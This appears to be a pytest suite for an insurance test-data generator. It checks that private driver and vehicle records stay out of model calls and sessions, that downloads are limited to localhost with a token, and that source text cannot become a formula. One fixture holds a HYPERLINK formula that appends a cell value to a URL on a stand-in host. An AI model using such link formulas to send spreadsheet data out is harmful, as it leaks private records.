"""Local MCA source data must stay out of model calls and stored sessions."""
from io import BytesIO
from datetime import datetime

from fastapi.testclient import TestClient
from openpyxl import Workbook, load_workbook
import pytest

from app import main
from app.policies.mca_local_data import LocalAutoDataError, apply_mca_local_data


def _source(root, *, vehicle_count=2):
    folder = root / "MCA"
    folder.mkdir()
    book = Workbook()
    policy = book.active
    policy.title = "Policy"
    policy.append(["Name", "Address", "City", "State", "Zip Code"])
    policy.append(["Private Insured", "Private Street", "Boston", "MA", "02108"])
    driver = book.create_sheet("Driver")
    driver.append(["DRVNAM", "FSTNAM", "MIDNAM", "LSTNAM", "DTEBTH", "DRVAGE", "DRVSEX", "LICNUM", "LICSTE", "LICSUS"])
    driver.append(["Private Driver", "Private", "", "Driver", "01011990", "36", "F", "PRIVATE-LIC-1", "MA", "Active"])
    vehicle = book.create_sheet("Veh")
    vehicle.append(["VEHID", "MODLYR", "PLATEN", "PLATET", "Make/Model", "Style", "LOCCTY", "LOCZIP", "BODTYP"])
    for index in range(vehicle_count):
        vehicle.append([f"1HGCM82633A{index:06d}", "2020", f"PRIVATE-PLATE-{index}", "Passenger", "Private Model", "Sedan", "Boston", "02108", "Car"])
    book.save(folder / "MCA LIC, VIN NUM 1.xlsx")


def _generated():
    return {
        "Policy": {"original_headers": ["Test Case No", "Insured Name", "Street", "City", "State", "Zip code"],
                   "unique_headers": ["Test Case No", "Insured Name", "Street", "City", "State", "Zip code"],
                   "data": [{"Test Case No": f"TS-01-{step:02d}", "Insured Name": "synthetic"} for step in range(1, 5)]},
        "Driver": {"original_headers": ["Test Case #", "Full Name", "License Number", "Named Insured", "Date of Birth (mmddyyyy)"],
                   "unique_headers": ["Test Case #", "Full Name", "License Number", "Named Insured", "Date of Birth (mmddyyyy)"],
                   "data": [{"Test Case #": f"TS-01-{step:02d}-01", "Full Name": "synthetic"} for step in range(1, 5)]},
        "Vehicle": {"original_headers": ["Test Case", "VIN", "Make/Model", "Zip", "Zip"],
                    "unique_headers": ["Test Case", "VIN", "Make/Model", "Zip", "Zip (Col 5)"],
                    "data": [{"Test Case": f"TS-01-{step:02d}-{detail:02d}", "VIN": "synthetic", "Zip (Col 5)": "loss-payee-zip"}
                             for step in range(1, 5) for detail in (1, 2)]},
    }


def test_private_records_follow_scenario_and_detail_without_mutating_generated_rows(tmp_path):
    _source(tmp_path)
    generated = _generated()
    result, sourced = apply_mca_local_data(generated, tmp_path)
    assert [row["Insured Name"] for row in result["Policy"]["data"]] == ["Private Insured"] * 4
    assert [row["License Number"] for row in result["Driver"]["data"]] == ["PRIVATE-LIC-1"] * 4
    assert [row["VIN"] for row in result["Vehicle"]["data"]] == ["1HGCM82633A000000", "1HGCM82633A000001"] * 4
    assert all(row["Zip (Col 5)"] == "loss-payee-zip" for row in result["Vehicle"]["data"])
    assert result["Vehicle"]["data"][0]["Zip"] == "02108"
    assert generated["Policy"]["data"][0]["Insured Name"] == "synthetic"
    assert generated["Vehicle"]["data"][0]["VIN"] == "synthetic"
    assert "VIN" in sourced["Vehicle"]


def test_private_mode_fails_closed_when_vehicle_records_are_insufficient(tmp_path):
    _source(tmp_path, vehicle_count=1)
    with pytest.raises(LocalAutoDataError, match="Vehicle"):
        apply_mca_local_data(_generated(), tmp_path)


def test_vehicle_with_missing_location_zip_is_not_used(tmp_path):
    _source(tmp_path)
    source = tmp_path / "MCA" / "MCA LIC, VIN NUM 1.xlsx"
    book = load_workbook(source)
    book["Veh"]["H2"] = None
    book.save(source)
    with pytest.raises(LocalAutoDataError, match="Vehicle"):
        apply_mca_local_data(_generated(), tmp_path)


def test_typed_source_date_and_numeric_zip_keep_target_format(tmp_path):
    _source(tmp_path)
    source = tmp_path / "MCA" / "MCA LIC, VIN NUM 1.xlsx"
    book = load_workbook(source)
    book["Driver"]["E2"] = datetime(1990, 1, 1)
    book["Policy"]["E2"] = 2108
    book["Veh"]["H2"] = 2108
    book.save(source)
    result, _ = apply_mca_local_data(_generated(), tmp_path)
    assert result["Driver"]["data"][0]["Date of Birth (mmddyyyy)"] == "01011990"
    assert result["Policy"]["data"][0]["Zip code"] == "02108"
    assert result["Vehicle"]["data"][0]["Zip"] == "02108"


def test_local_source_root_inside_repository_is_rejected(monkeypatch, tmp_path):
    _source(tmp_path)
    from app.policies import mca_local_data
    monkeypatch.setattr(mca_local_data, "REPOSITORY_ROOT", tmp_path.parent)
    with pytest.raises(LocalAutoDataError, match="outside the repository"):
        apply_mca_local_data(_generated(), tmp_path)


def test_source_values_are_not_present_during_mca_model_generation(monkeypatch, tmp_path):
    _source(tmp_path)
    monkeypatch.setenv("LOCAL_AUTO_DATA_DIR", str(tmp_path))
    calls = []

    def fake_generate(**kwargs):
        calls.append(kwargs)
        return [dict.fromkeys(kwargs["headers"], "synthetic") for _ in range(kwargs["row_count_override"])]

    monkeypatch.setattr(main, "generate_test_data", fake_generate)
    generated = _generated()
    main.sessions["private-generation"] = {
        "policy_type": "MCA", "filename": "MCA_example.xlsx",
        "headers_by_sheet": {name: entry["original_headers"] for name, entry in generated.items()},
        "unique_headers_by_sheet": {name: entry["unique_headers"] for name, entry in generated.items()},
    }
    try:
        response = TestClient(main.app).post("/api/generate", json={"session_id": "private-generation", "row_count": 1})
        assert response.status_code == 200, response.text
        assert calls
        assert "Private Insured" not in str(calls)
        assert "PRIVATE-LIC-1" not in str(calls)
        assert "Private Insured" not in str(main.sessions["private-generation"])
    finally:
        main.sessions.pop("private-generation", None)


def test_mca_download_reads_local_data_only_after_generation_and_does_not_store_it(monkeypatch, tmp_path):
    _source(tmp_path, vehicle_count=2)
    monkeypatch.setenv("LOCAL_AUTO_DATA_DIR", str(tmp_path))
    monkeypatch.setenv("LOCAL_AUTO_DATA_TOKEN", "synthetic-local-export-key-1234567890")
    generated = _generated()
    main.sessions["private-mca"] = {
        "policy_type": "MCA", "generated_data_by_sheet": generated,
        "formula_templates_by_sheet": {"Policy": {
            1: {"origin": "A2", "formula": '=HYPERLINK("https://example.invalid/?v="&B2)'},
            2: {"origin": "B2", "formula": "=SUM(1,1)"},
        }},
    }
    try:
        remote = TestClient(main.app)
        assert remote.get("/api/download/private-mca").status_code == 403
        local = TestClient(main.app, base_url="http://127.0.0.1", client=("127.0.0.1", 50000),
                           headers={"Origin": "http://localhost:5173"})
        assert TestClient(main.app, client=("127.0.0.1", 50000),
                          headers={"Origin": "https://data-gen-ai-1.onrender.com"}).get(
                              "/api/download/private-mca").status_code == 403
        assert local.get("/api/download/private-mca").status_code == 401
        assert local.get("/api/download/private-mca", headers={"X-Local-Data-Token": "wrong"}).status_code == 401
        response = local.get("/api/download/private-mca", headers={"X-Local-Data-Token": "synthetic-local-export-key-1234567890"})
        assert response.status_code == 200
        book = load_workbook(BytesIO(response.content), data_only=True)
        assert book["Policy"]["A2"].value == "TS-01-01"
        assert book["Policy"]["B2"].value == "Private Insured"
        assert book["Driver"]["C2"].value == "PRIVATE-LIC-1"
        assert book["Vehicle"]["B2"].value == "1HGCM82633A000000"
        assert generated["Policy"]["data"][0]["Insured Name"] == "synthetic"
    finally:
        main.sessions.pop("private-mca", None)


def test_private_excel_text_cannot_become_an_output_formula(monkeypatch, tmp_path):
    _source(tmp_path)
    source = tmp_path / "MCA" / "MCA LIC, VIN NUM 1.xlsx"
    book = load_workbook(source)
    book["Policy"]["A2"] = "=SUM(1,1)"
    book["Policy"]["A2"].data_type = "s"
    book.save(source)
    monkeypatch.setenv("LOCAL_AUTO_DATA_DIR", str(tmp_path))
    monkeypatch.setenv("LOCAL_AUTO_DATA_TOKEN", "synthetic-local-export-key-1234567890")
    main.sessions["private-formula"] = {"policy_type": "MCA", "generated_data_by_sheet": _generated()}
    try:
        client = TestClient(main.app, base_url="http://127.0.0.1", client=("127.0.0.1", 50000),
                            headers={"Origin": "http://localhost:5173"})
        response = client.get("/api/download/private-formula", headers={"X-Local-Data-Token": "synthetic-local-export-key-1234567890"})
        assert response.status_code == 200
        output = load_workbook(BytesIO(response.content))
        assert output["Policy"]["B2"].value == "=SUM(1,1)"
        assert output["Policy"]["B2"].data_type == "s"
    finally:
        main.sessions.pop("private-formula", None)


def _with_premium(generated):
    generated["Premium screen"] = {
        "original_headers": ["Test Case No", "Year", "Make/Model", "Style", "Bodily Injury"],
        "unique_headers": ["Test Case No", "Year", "Make/Model", "Style", "Bodily Injury"],
        "data": [{"Test Case No": f"TS-01-{step:02d}-{detail:02d}", "Year": "1999", "Make/Model": "llm",
                  "Style": "llm", "Bodily Injury": "100/300"} for step in range(1, 5) for detail in (1, 2)],
    }
    return generated


def test_premium_screen_vehicle_details_come_from_the_same_source_vehicle(tmp_path):
    _source(tmp_path)
    source = tmp_path / "MCA" / "MCA LIC, VIN NUM 1.xlsx"
    book = load_workbook(source)
    book["Veh"]["E3"] = "Second Model"
    book.save(source)
    result, sourced = apply_mca_local_data(_with_premium(_generated()), tmp_path)
    vehicle, premium = result["Vehicle"]["data"], result["Premium screen"]["data"]
    for veh_row, prem_row in zip(vehicle, premium):
        assert veh_row["Test Case"] == prem_row["Test Case No"]
        assert prem_row["Make/Model"] == veh_row["Make/Model"]
    assert [row["Make/Model"] for row in premium[:2]] == ["Private Model", "Second Model"]
    assert all(row["Year"] == "2020" and row["Style"] == "Sedan" for row in premium)
    assert all(row["Bodily Injury"] == "100/300" for row in premium)  # non-vehicle columns untouched
    assert sourced["Premium screen"] == {"Year", "Make/Model", "Style"}


def test_whole_number_floats_are_written_exactly_as_in_the_sheet(tmp_path):
    _source(tmp_path)
    source = tmp_path / "MCA" / "MCA LIC, VIN NUM 1.xlsx"
    book = load_workbook(source)
    book["Veh"]["B2"] = 2020.0
    book["Veh"]["C2"] = 123456.0
    book["Veh"]["H2"] = 2108.0
    book.save(source)
    result, _ = apply_mca_local_data(_with_premium(_generated()), tmp_path)
    assert result["Vehicle"]["data"][0]["Zip"] == "02108"
    assert result["Premium screen"]["data"][0]["Year"] == "2020"


def test_private_merge_cannot_put_a_non_dropdown_value_in_vehicle_type(tmp_path):
    from app.rulebook.configured import active_rulebook, keep_dropdowns
    _source(tmp_path)
    source = tmp_path / "MCA" / "MCA LIC, VIN NUM 1.xlsx"
    book = load_workbook(source)
    book["Veh"]["I3"] = "truck"                       # second vehicle: case variant of an option
    book.save(source)
    generated = _generated()
    generated["Vehicle"]["original_headers"].append("Type")
    generated["Vehicle"]["unique_headers"].append("Type")
    for row in generated["Vehicle"]["data"]:
        row["Type"] = "Private Passenger"
    merged, _ = apply_mca_local_data(generated, tmp_path)
    result = keep_dropdowns(active_rulebook("MCA"), merged, generated)
    types = [row["Type"] for row in result["Vehicle"]["data"]]
    assert types[0] == "Private Passenger"            # source "Car" is not an option -> keep generated
    assert types[1] == "Truck"                        # source "truck" -> canonical option
    assert result["Vehicle"]["data"][0]["VIN"] == "1HGCM82633A000000"   # non-dropdown fields still sourced
